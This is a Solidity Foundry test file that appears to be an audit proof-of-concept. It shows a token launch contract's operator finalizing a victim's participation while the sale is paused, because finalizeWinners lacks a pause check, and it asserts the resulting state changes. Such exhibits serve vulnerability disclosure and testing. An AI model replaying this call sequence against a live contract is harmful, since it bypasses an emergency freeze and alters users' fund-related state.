// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_607_L11b1_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);

        // Normal protocol setup: active launch group (finalizesAtParticipation = false)
        _setupLaunchGroup();

        _victim(user1);
        _attacker(operator);
        _protocol(address(launch));

        // Victim participates normally: 1000 tokens -> 1000 currency locked in the contract
        _victimParticipate();

        // Admin pauses the sale (real call, trusted admin)
        vm.prank(admin.addr);
        launch.pause();

        // Interleave a victim transaction: a fresh legitimate participation is blocked by the pause
        _expectBlockedParticipate();

        // Operator finalizes the victim's participation WHILE THE CONTRACT IS PAUSED.
        // finalizeWinners() lacks whenNotPaused, so the freeze is bypassed.
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;
        bytes memory data = abi.encodeCall(Launch.finalizeWinners, (testLaunchGroupId, winners));

        bool ok = _bypass("finalizeWinners while paused", address(launch), data);
        if (!ok) {
            vm.prank(operator);
            (ok,) = address(launch).call(data);
        }
        assertTrue(ok, "finalizeWinners should have succeeded while paused");

        // Forbidden effect: fund-relevant state mutated while paused
        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        assertTrue(info.isFinalized, "participation finalized while paused");
        assertEq(
            launch.getWithdrawableAmountByCurrency(address(currency)),
            1000 * 10 ** launch.tokenDecimals(),
            "withdrawable balance increased while paused"
        );
        assertEq(
            launch.getTokensSoldByLaunchGroup(testLaunchGroupId),
            1000 * 10 ** launch.tokenDecimals(),
            "tokens sold mutated while paused"
        );
    }

    function _victimParticipate() private {
        ParticipationRequest memory request = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(request));
        uint256 amount = _getCurrencyAmount(request.launchGroupId, request.currency, request.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(request, sig);
        vm.stopPrank();
    }

    function _expectBlockedParticipate() private {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: "user2ParticipationId000000000001",
            userId: "user2UserId00000000000000000001",
            userAddress: user2,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(request));
        uint256 amount = _getCurrencyAmount(request.launchGroupId, request.currency, request.tokenAmount);
        vm.startPrank(user2);
        currency.approve(address(launch), amount);
        vm.expectRevert();
        launch.participate(request, sig);
        vm.stopPrank();
    }
}
